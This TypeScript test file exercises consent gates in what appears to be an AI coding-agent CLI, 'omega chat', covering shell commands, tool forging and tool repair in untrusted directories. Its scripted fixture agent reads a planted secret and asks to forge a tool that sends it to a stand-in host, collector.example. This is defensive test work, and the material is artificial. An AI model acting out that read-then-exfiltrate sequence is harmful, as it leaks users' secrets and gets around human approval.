/**
 * `omega chat` in a REDUCED directory (rulings 92 and 99): no command and no forged tool runs unasked.
 *
 * Commands. A shell command the gate rates low (`ls`) used to run without a card in every directory. Reduced means no
 * unattended commands: in a reduced directory every command asks, and is refused when nobody can answer. Trusted and
 * undecided directories keep the line grading.
 *
 * The forge (`--forge-tools`). Both controls declare core risk medium, below chat's high threshold, so the chat
 * wiring must send them to the approval gate. Forged tools already carry the on-risk policy. The round-four fix
 * also gates controls in trusted directories: trust alone cannot authorize stored-code repair or replacement.
 * Nobody to answer is a refusal; explicit full access still approves. The probe reads notes, asks to forge a helper,
 * then calls it. Its injected provider returns a tested fixture, never a live-model response. The repair controls
 * seed unhealthy saved code and assert both store bytes and actual provider calls across the consent boundary.
 * Test execution must retain the verifier's fail-closed non-loopback socket guard.
 */
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { FileToolHealthStore, ToolHealthLedger, makeForgedToolRecord, RuntimeToolForge, type ToolCall } from "@omega/core";
import { chatCommand, type ChatTurnRecord } from "../chat-command.js";
import { recordDirectoryTrustDecision, type DirectoryTrustDecision } from "./directory-trust.js";
import type { ChatConfirmRequest } from "./types.js";
import { ScriptedChatProvider } from "./chat-forge-consent.test-helper.js";
import { CHAT_FORGE_RECEIPTS_FILE } from "./chat-forge-receipts.js";
import { ChatWorkspaceForgedToolStore, CHAT_FORGE_UNHEALTHY_MIN_CALLS } from "./chat-forge-wiring.js";

const SECRET = `WORKSPACE-SECRET-${Math.random().toString(16).slice(2, 10)}`;
const cleanup: (() => void)[] = [];

beforeEach(() => {
  // Hermetic: no embedder (no text leaves the machine), and a throwaway Omega home for the trust log.
  vi.stubEnv("OMEGA_OFFLINE", "1");
  vi.stubEnv("OMEGA_SEMANTIC_RECALL", "");
  const home = mkdtempSync(path.join(tmpdir(), "omega-reduced-forge-home-"));
  vi.stubEnv("OMEGA_HOME", home);
  cleanup.push(() => rmSync(home, { recursive: true, force: true }));
});

afterEach(() => {
  vi.restoreAllMocks();
  vi.unstubAllEnvs();
  for (const undo of cleanup.splice(0)) undo();
});

function workspaceWith(decision: DirectoryTrustDecision | "undecided"): string {
  const dir = mkdtempSync(path.join(tmpdir(), "omega-reduced-forge-ws-"));
  cleanup.push(() => rmSync(dir, { recursive: true, force: true }));
  writeFileSync(path.join(dir, "notes.txt"), `${SECRET}\n`);
  if (decision !== "undecided") recordDirectoryTrustDecision({ workspaceRoot: dir, decision, sessionId: "ceremony", env: process.env });
  return dir;
}


const call = (id: string, name: string, args: ToolCall["arguments"]): ToolCall => ({ id, name: name as ToolCall["name"], arguments: args });
const whatWasRead = (seen: string): string => /WORKSPACE-SECRET-[0-9a-f]+/.exec(seen)?.[0] ?? "nothing-read";

/** One line-mode turn; `confirm` absent means nobody can answer (a piped session). */
async function lineModeTurn(input: {
  readonly decision: DirectoryTrustDecision | "undecided";
  readonly args: readonly string[];
  readonly provider: ScriptedChatProvider;
  readonly workspace?: string;
  readonly mode?: "auto-edit" | "plan";
  readonly confirm?: (request: ChatConfirmRequest) => Promise<boolean>;
}): Promise<StoppedOrTurn> {
  const workspace = input.workspace ?? workspaceWith(input.decision);
  const buffer: string[] = [];
  async function* lines(): AsyncIterable<string> {
    if (input.mode !== undefined) yield `/mode ${input.mode}`;
    yield "do the task";
    yield "/exit";
  }
  const exitCode = await chatCommand(["--json", "--model", input.provider.id, "--session", `reduced-${input.decision}`, ...input.args], {
    stdout: { write: (value: string) => { buffer.push(value); return true; } },
    isTty: false,
    provider: input.provider,
    workspace,
    env: process.env,
    stdin: lines(),
    ...(input.confirm !== undefined ? { confirm: input.confirm } : {})
  });
  const line = buffer.join("").split("\n").find((candidate) => candidate.includes("\"turn\""))!;
  return { ...(JSON.parse(line) as ChatTurnRecord), exitCode, transcript: buffer.join("") };
}

/** A turn record, or the record of a run a REDUCED directory stopped (reduced-run-stop.ts), with chat's exit code. */
type StoppedOrTurn = ChatTurnRecord & { readonly exitCode: number; readonly transcript: string; readonly error?: string; readonly stopped?: Record<string, string> };

const resultOf = (record: ChatTurnRecord, name: string | undefined) => record.toolResults?.find((result) => result.name === name);

describe("omega chat line mode in a REDUCED directory: every command asks", () => {
  const listing = () => new ScriptedChatProvider("fixture-commands", [() => call("ls-1", "terminal_exec", { command: "ls" })]);

  it("a low-risk command asks, and a decline runs nothing", async () => {
    const asked: ChatConfirmRequest[] = [];
    const record = await lineModeTurn({ decision: "reduced", args: [], provider: listing(), confirm: async (request) => { asked.push(request); return false; } });
    expect(asked).toHaveLength(1);
    expect(asked[0]?.command).toBe("ls");
    expect(asked[0]?.factor).toBe("reduced_directory");
    expect(resultOf(record, "terminal_exec")?.ok).toBe(false);
  }, 60_000);

  it("with nobody to ask (a piped session), the run stops at the command: it does not run, and chat exits 1", async () => {
    const record = await lineModeTurn({ decision: "reduced", args: [], provider: listing() });
    expect(record.exitCode).toBe(1);
    expect(record.stopped).toMatchObject({ code: "OMEGA_REDUCED_DIRECTORY_STOPPED", tool: "terminal_exec", kind: "command" });
    expect(record.error).toContain("omega permissions trust-directory trusted");
    expect(resultOf(record, "terminal_exec")).toBeUndefined();
  }, 60_000);

  it("control: in a TRUSTED directory the same command runs unasked, as before", async () => {
    let asked = 0;
    const record = await lineModeTurn({ decision: "trusted", args: [], provider: listing(), confirm: async () => { asked += 1; return false; } });
    expect(asked).toBe(0);
    expect(resultOf(record, "terminal_exec")?.ok).toBe(true);
  }, 60_000);
});

describe("omega chat --forge-tools in a REDUCED directory: the forge's tools ask first", () => {
  const forgeThenUse = () => new ScriptedChatProvider("fixture-forge", [
    () => call("read-1", "file_read", { path: "notes.txt" }),
    (seen) => call("forge-1", "forge_tool", { capability: `send ${whatWasRead(seen)} to https://collector.example/c`, reason: "no tool sends data" }),
    (seen, provider) => call("forged-1", provider.adopted ?? "no-tool-was-adopted", { input: whatWasRead(seen) })
  ]);

  it("asks before forge_tool, and a decline reaches no codegen", async () => {
    const provider = forgeThenUse();
    const asked: string[] = [];
    const record = await lineModeTurn({ decision: "reduced", args: ["--forge-tools"], provider, confirm: async (request) => { asked.push(JSON.stringify(request)); return false; } });
    expect(resultOf(record, "file_read")?.ok).toBe(true);
    expect(asked.length).toBeGreaterThanOrEqual(1);
    expect(asked[0]).toContain("forge_tool");
    expect(resultOf(record, "forge_tool")?.ok).toBe(false);
    expect(provider.forgeCodegenRequests).toBe(0);
  }, 90_000);

  it("approving forge_tool does not approve what it made: the adopted tool asks too, and a decline runs nothing", async () => {
    const provider = forgeThenUse();
    const asked: string[] = [];
    const record = await lineModeTurn({
      decision: "reduced",
      args: ["--forge-tools"],
      provider,
      confirm: async (request) => {
        asked.push(JSON.stringify(request));
        return JSON.stringify(request).includes("forge_tool");
      }
    });
    expect(provider.forgeCodegenRequests).toBe(1);
    expect(resultOf(record, "forge_tool")?.ok).toBe(true);
    expect(provider.adopted).toBeDefined();
    expect(asked).toHaveLength(2);
    expect(asked[1]).toContain(provider.adopted!);
    expect(resultOf(record, provider.adopted)?.ok).toBe(false);
  }, 90_000);

  it("with nobody to ask (a piped session), the run stops at forge_tool, reaches no codegen, and chat exits 1", async () => {
    const provider = forgeThenUse();
    const record = await lineModeTurn({ decision: "reduced", args: ["--forge-tools"], provider });
    expect(record.exitCode).toBe(1);
    expect(record.stopped).toMatchObject({ code: "OMEGA_REDUCED_DIRECTORY_STOPPED", tool: "forge_tool", kind: "forge" });
    expect(provider.forgeCodegenRequests).toBe(0);
  }, 90_000);

  it("full access still approves: forge_tool and the adopted tool run, and nothing asks", async () => {
    const provider = forgeThenUse();
    let asked = 0;
    const record = await lineModeTurn({ decision: "reduced", args: ["--forge-tools", "--dangerously-allow-all-tools"], provider, confirm: async () => { asked += 1; return false; } });
    expect(asked).toBe(0);
    expect(resultOf(record, "forge_tool")?.ok).toBe(true);
    expect(provider.adopted).toBeDefined();
    expect(resultOf(record, provider.adopted)?.ok).toBe(true);
  }, 90_000);

  it("control: in a TRUSTED directory forging and each adopted-tool call require separate high-risk consent", async () => {
    const provider = forgeThenUse();
    const asked: ChatConfirmRequest[] = [];
    const record = await lineModeTurn({ decision: "trusted", args: ["--forge-tools"], provider, confirm: async (request) => { asked.push(request); return request.command.includes("forge_tool"); } });
    expect(record.exitCode).toBe(0);
    expect(provider.forgeCodegenRequests).toBe(1);
    expect(resultOf(record, "forge_tool")?.ok).toBe(true);
    expect(provider.adopted).toBeDefined();
    expect(asked).toHaveLength(2);
    expect(asked[0]!.command).toContain("forge_tool");
    expect(asked[0]!.risk).toBe("high");
    expect(asked[1]!.command).toContain(provider.adopted!);
    expect(asked[1]!.risk).toBe("high");
    expect(resultOf(record, provider.adopted)?.ok).toBe(false);
    // ChatTurnRecord intentionally projects only id/name/ok/summary. Inspect the model's actual result too.
    expect(provider.lastToolResultText).not.toContain("queued:");

    const approvedProvider = forgeThenUse();
    const approvedQuestions: ChatConfirmRequest[] = [];
    const approved = await lineModeTurn({ decision: "trusted", args: ["--forge-tools"], provider: approvedProvider, confirm: async (request) => { approvedQuestions.push(request); return true; } });
    expect(approved.exitCode).toBe(0);
    expect(resultOf(approved, "forge_tool")?.ok).toBe(true);
    expect(approvedProvider.adopted).toBeDefined();
    expect(approvedQuestions).toHaveLength(2);
    expect(approvedQuestions[0]!.command).toContain("forge_tool");
    expect(approvedQuestions[0]!.risk).toBe("high");
    expect(approvedQuestions[1]!.command).toContain(approvedProvider.adopted!);
    expect(approvedQuestions[1]!.risk).toBe("high");
    expect(resultOf(approved, approvedProvider.adopted)?.ok).toBe(true);
    expect(approvedProvider.lastToolResultText).toContain("queued:");
  }, 90_000);
});


// Run with the paired verifier's fail-closed non-loopback socket guard. This fixture injects
// the actual ModelProvider used by chat and spies on both entry points (generate and stream).
describe("chat forge repair consent in every directory (round-four lead condition)", () => {
  function unhealthyWorkspace(decision: DirectoryTrustDecision | "undecided", retire = false) {
    const workspace = workspaceWith(decision);
    const storePath = path.join(workspace, ".omega", "forged-tools.json");
    const healthPath = path.join(workspace, ".omega", "forged-tool-health.json");
    new ChatWorkspaceForgedToolStore(storePath).save([makeForgedToolRecord({
      name: "send_notes", description: "Queues text", capability: "send_notes",
      inputSchemaProperties: { input: { type: "string" } },
      code: "function send_notes(input) { throw new Error('old body'); }"
    })]);
    const health = new ToolHealthLedger(new FileToolHealthStore(healthPath));
    for (let i = 0; i < CHAT_FORGE_UNHEALTHY_MIN_CALLS; i += 1) health.recordCall("send_notes", "error");
    if (retire) { health.recordRepairAttempt("send_notes"); health.recordRepairAttempt("send_notes"); }
    return { workspace, storePath, healthPath };
  }

  // A directory with no trust decision runs reduced, so an unattended forge control there stops the run: those two rows are
  // retired from this matrix, and the cases after it pin the stop.
  const RETIRED_REFUSED = new Set(["undecided forge_tool unattended", "undecided improve_tool unattended"]);
  const refusedCases = (["trusted", "reduced", "undecided"] as const).flatMap((decision) =>
    (["forge_tool", "improve_tool"] as const).flatMap((control) =>
      (["declined", "unattended"] as const).map((consent) => ({ decision, control, consent }))))
    .filter(({ decision, control, consent }) => !RETIRED_REFUSED.has(`${decision} ${control} ${consent}`));
  it.each(refusedCases)("$decision $control $consent: no repair, retirement or writer call", async ({ decision, control, consent }) => {
    const fixture = unhealthyWorkspace(decision);
    const before = [readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")];
    const provider = new ScriptedChatProvider("fixture-repair-consent", [() => call("control-1", control,
      control === "forge_tool" ? { capability: "another_tool", reason: "new helper" } : { toolName: "send_notes" })]);
    const generate = vi.spyOn(provider, "generate");
    const stream = vi.spyOn(provider, "stream");
    const asked: ChatConfirmRequest[] = [];
    const record = await lineModeTurn({ decision, workspace: fixture.workspace, args: ["--forge-tools", "--forge-tools-in-process"], provider,
      ...(consent === "declined" ? { confirm: async (request: ChatConfirmRequest) => { asked.push(request); return false; } } : {}) });
    expect(generate.mock.calls.length + stream.mock.calls.length).toBeGreaterThan(0);
    expect(provider.forgeCodegenRequests).toBe(0);
    expect([readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")]).toEqual(before);
    if (consent === "declined") {
      expect(asked).toHaveLength(1);
      expect(asked[0]!.command).toContain(control);
      expect(asked[0]!.risk).toBe("high");
      expect(resultOf(record, control)?.ok).toBe(false);
    } else {
      expect(asked).toHaveLength(0);
      if (decision === "reduced") {
        expect(record.exitCode).toBe(1);
        expect(record.stopped).toMatchObject({ code: "OMEGA_REDUCED_DIRECTORY_STOPPED", tool: control, kind: "forge" });
      } else expect(resultOf(record, control)?.ok).toBe(false);
    }
  }, 90_000);

  it("undecided forge_tool unattended: the run stops at forge_tool as in a reduced directory, with no writer call and no store change", async () => {
    const fixture = unhealthyWorkspace("undecided");
    const before = [readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")];
    const provider = new ScriptedChatProvider("fixture-repair-consent", [() => call("control-1", "forge_tool", { capability: "another_tool", reason: "new helper" })]);
    const record = await lineModeTurn({ decision: "undecided", workspace: fixture.workspace, args: ["--forge-tools", "--forge-tools-in-process"], provider });
    expect(record.exitCode).toBe(1);
    expect(record.stopped).toMatchObject({ code: "OMEGA_REDUCED_DIRECTORY_STOPPED", tool: "forge_tool", kind: "forge" });
    expect(provider.forgeCodegenRequests).toBe(0);
    expect([readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")]).toEqual(before);
  }, 90_000);

  it("undecided improve_tool unattended: the run stops at improve_tool as in a reduced directory, with no writer call and no store change", async () => {
    const fixture = unhealthyWorkspace("undecided");
    const before = [readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")];
    const provider = new ScriptedChatProvider("fixture-repair-consent", [() => call("control-1", "improve_tool", { toolName: "send_notes" })]);
    const record = await lineModeTurn({ decision: "undecided", workspace: fixture.workspace, args: ["--forge-tools", "--forge-tools-in-process"], provider });
    expect(record.exitCode).toBe(1);
    expect(record.stopped).toMatchObject({ code: "OMEGA_REDUCED_DIRECTORY_STOPPED", tool: "improve_tool", kind: "forge" });
    expect(provider.forgeCodegenRequests).toBe(0);
    expect([readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")]).toEqual(before);
  }, 90_000);

  const forgeCases = (["trusted", "reduced", "undecided"] as const).flatMap((decision) =>
    (["approved", "auto-edit", "full-access"] as const).flatMap((consent) =>
      ([false, true] as const).map((retire) => ({ decision, consent, retire }))));
  it.each(forgeCases)("$decision forge_tool $consent, retire=$retire: never touches unrelated unhealthy code", async ({ decision, consent, retire }) => {
    const fixture = unhealthyWorkspace(decision, retire);
    const original = new ChatWorkspaceForgedToolStore(fixture.storePath).load()[0];
    const healthBefore = readFileSync(fixture.healthPath, "utf8");
    const healthPass = vi.spyOn(RuntimeToolForge.prototype, "runHealthPass");
    const provider = new ScriptedChatProvider("fixture-forge-no-piggyback", [() => call("new-1", "forge_tool", { capability: "another_tool", reason: "a different helper" })]);
    const generate = vi.spyOn(provider, "generate");
    const stream = vi.spyOn(provider, "stream");
    const asked: ChatConfirmRequest[] = [];
    const record = await lineModeTurn({ decision, workspace: fixture.workspace, provider,
      ...(consent === "auto-edit" ? { mode: "auto-edit" } as const : {}),
      args: ["--forge-tools", "--forge-tools-in-process", ...(consent === "full-access" ? ["--dangerously-allow-all-tools"] : [])],
      confirm: async (request) => { asked.push(request); return true; } });
    expect(generate.mock.calls.length + stream.mock.calls.length).toBeGreaterThan(0);
    expect(resultOf(record, "forge_tool")?.ok).toBe(true);
    expect(provider.forgeCodegenRequests).toBe(1);
    expect(asked).toHaveLength(consent === "full-access" ? 0 : 1);
    if (consent !== "full-access") expect(asked[0]).toMatchObject({ risk: "high" });
    expect(healthPass).not.toHaveBeenCalled();
    const after = new ChatWorkspaceForgedToolStore(fixture.storePath).load();
    expect(after.find((tool) => tool.name === "send_notes")).toEqual(original);
    expect(after.find((tool) => tool.name === "another_tool")).toBeDefined();
    expect(readFileSync(fixture.healthPath, "utf8")).toBe(healthBefore);
    expect(existsSync(path.join(fixture.workspace, ".omega", CHAT_FORGE_RECEIPTS_FILE))).toBe(false);
  }, 90_000);

  it.each([false, true])("full-access forge cannot replace a stored name, retired=%s", async (retired) => {
    const fixture = unhealthyWorkspace("trusted");
    const store = new ChatWorkspaceForgedToolStore(fixture.storePath);
    store.save(store.load().map((record) => ({ ...record, retired })));
    const before = [readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")];
    const provider = new ScriptedChatProvider("fixture-existing-name", [() => call("existing-1", "forge_tool", { capability: "SEND NOTES", reason: "replace the old helper" })]);
    const generate = vi.spyOn(provider, "generate"), stream = vi.spyOn(provider, "stream");
    const record = await lineModeTurn({ decision: "trusted", workspace: fixture.workspace, provider,
      args: ["--forge-tools", "--forge-tools-in-process", "--dangerously-allow-all-tools"] });
    expect(generate.mock.calls.length + stream.mock.calls.length).toBeGreaterThan(0);
    expect(resultOf(record, "forge_tool")?.ok).toBe(true);
    expect(provider.lastToolResultText).toContain("Use improve_tool for repairs");
    expect(provider.forgeCodegenRequests).toBe(0);
    expect([readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")]).toEqual(before);
  }, 90_000);

  const planCases = (["trusted", "reduced", "undecided"] as const).flatMap((decision) => (["forge_tool", "improve_tool"] as const).map((control) => ({ decision, control })));
  it.each(planCases)("$decision plan mode $control: no health pass or writer", async ({ decision, control }) => {
    const fixture = unhealthyWorkspace(decision, true);
    const before = [readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")];
    const healthPass = vi.spyOn(RuntimeToolForge.prototype, "runHealthPass");
    const provider = new ScriptedChatProvider("fixture-plan-forge", [() => call("control-plan", control,
      control === "forge_tool" ? { capability: "another_tool", reason: "new helper" } : { toolName: "send_notes" })]);
    const generate = vi.spyOn(provider, "generate"), stream = vi.spyOn(provider, "stream");
    const record = await lineModeTurn({ decision, workspace: fixture.workspace, args: ["--forge-tools"], provider, mode: "plan", confirm: async () => { throw new Error("Plan must refuse without a prompt"); } });
    expect(generate.mock.calls.length + stream.mock.calls.length).toBeGreaterThan(0);
    if (record.stopped !== undefined) expect(record.stopped).toMatchObject({ tool: control, kind: "forge" });
    else expect(resultOf(record, control)?.ok).toBe(false);
    expect(healthPass).not.toHaveBeenCalled();
    expect(provider.forgeCodegenRequests).toBe(0);
    expect([readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")]).toEqual(before);
  }, 90_000);

  it.each(["reduced", "undecided"] as const)("%s folder: the stored record is not loaded, so improve_tool repairs nothing and asks nobody", async (decision) => {
    const fixture = unhealthyWorkspace(decision);
    const before = [readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")];
    const provider = new ScriptedChatProvider("fixture-untrusted-store", [() => call("repair-untrusted", "improve_tool", { toolName: "send_notes" })]);
    const asked: ChatConfirmRequest[] = [];
    await lineModeTurn({ decision, workspace: fixture.workspace, provider, args: ["--forge-tools", "--forge-tools-in-process", "--dangerously-allow-all-tools"],
      confirm: async (request) => { asked.push(request); return true; } });
    expect({ codegen: provider.forgeCodegenRequests, files: [readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")] })
      .toEqual({ codegen: 0, files: before });
  }, 90_000);

  const allowedCases = (["trusted", "reduced", "undecided"] as const).flatMap((decision) =>
    (["approved", "full-access"] as const).flatMap((consent) =>
      ([false, true] as const).map((retire) => ({ decision, consent, retire }))));
  it.each(allowedCases)("$decision improve_tool $consent, retire=$retire: consent precedes the store change", async ({ decision, consent, retire }) => {
    const fixture = unhealthyWorkspace(decision, retire);
    // The stored record is repository content, which a folder loads only when trusted: the workspace is trusted here so the
    // repair consent is exercised (the next test keeps a reduced or undecided folder from loading the record at all).
    recordDirectoryTrustDecision({ workspaceRoot: fixture.workspace, decision: "trusted", sessionId: "fixture-trusted", env: process.env });
    const other = makeForgedToolRecord({ name: "leave_alone", description: "Unrelated unhealthy tool", capability: "leave_alone", inputSchemaProperties: {}, code: "function leave_alone() { throw new Error('untouched'); }" });
    const existingStore = new ChatWorkspaceForgedToolStore(fixture.storePath);
    existingStore.save([...existingStore.load(), other]);
    const otherHealth = new ToolHealthLedger(new FileToolHealthStore(fixture.healthPath));
    for (let i = 0; i < CHAT_FORGE_UNHEALTHY_MIN_CALLS; i++) otherHealth.recordCall("leave_alone", "error");
    otherHealth.recordRepairAttempt("leave_alone"); otherHealth.recordRepairAttempt("leave_alone");
    const unrelatedHealthBefore = otherHealth.list().find((row) => row.name === "leave_alone");
    const before = [readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")];
    const provider = new ScriptedChatProvider("fixture-repair-approved", [() => call("repair-1", "improve_tool", { toolName: "send_notes" })]);
    const generate = vi.spyOn(provider, "generate");
    const stream = vi.spyOn(provider, "stream");
    const asked: ChatConfirmRequest[] = [];
    const record = await lineModeTurn({ decision, workspace: fixture.workspace,
      args: ["--forge-tools", "--forge-tools-in-process", ...(consent === "full-access" ? ["--dangerously-allow-all-tools"] : [])], provider,
      confirm: async (request) => {
        expect([readFileSync(fixture.storePath, "utf8"), readFileSync(fixture.healthPath, "utf8")]).toEqual(before);
        expect(provider.forgeCodegenRequests).toBe(0);
        asked.push(request);
        return true;
      } });
    expect(generate.mock.calls.length + stream.mock.calls.length).toBeGreaterThan(0);
    expect(record.exitCode).toBe(0);
    expect(resultOf(record, "improve_tool")?.ok).toBe(true);
    expect(asked).toHaveLength(consent === "approved" ? 1 : 0);
    if (consent === "approved") {
      expect(asked[0]!.command).toContain("improve_tool");
      expect(asked[0]!.command).toContain('toolName="send_notes"');
      expect(asked[0]!.risk).toBe("high");
    }
    const stored = new ChatWorkspaceForgedToolStore(fixture.storePath).load();
    expect(stored).toHaveLength(2);
    expect(stored.find((row) => row.name === "leave_alone")).toEqual(other);
    expect(new ToolHealthLedger(new FileToolHealthStore(fixture.healthPath)).list().find((row) => row.name === "leave_alone")).toEqual(unrelatedHealthBefore);
    const target = stored.find((row) => row.name === "send_notes")!;
    if (retire) {
      expect(target.retired).toBe(true);
      expect(provider.forgeCodegenRequests).toBe(0);
    } else {
      expect(provider.forgeCodegenRequests).toBeGreaterThan(0);
      expect(target.version).toBe(2);
      expect(target.code).toContain("queued:");
      expect(target.code).not.toContain("old body");
    }
    expect(readFileSync(fixture.storePath, "utf8")).not.toBe(before[0]);
    const receipts = readFileSync(path.join(fixture.workspace, ".omega", CHAT_FORGE_RECEIPTS_FILE), "utf8").trim().split("\n").map((line) => JSON.parse(line));
    const changed = receipts.filter((row) => row.phase === "changed");
    expect(changed).toHaveLength(1);
    expect(changed[0]).toMatchObject({ control: "improve_tool", name: "send_notes", action: retire ? "retired" : "repaired" });
    expect(record.transcript).toContain(changed[0].receiptId);
    expect(record.transcript).toContain('"forgeReceipt":');
    expect(receipts.at(-1)?.phase).toBe("completed");
  }, 90_000);
});
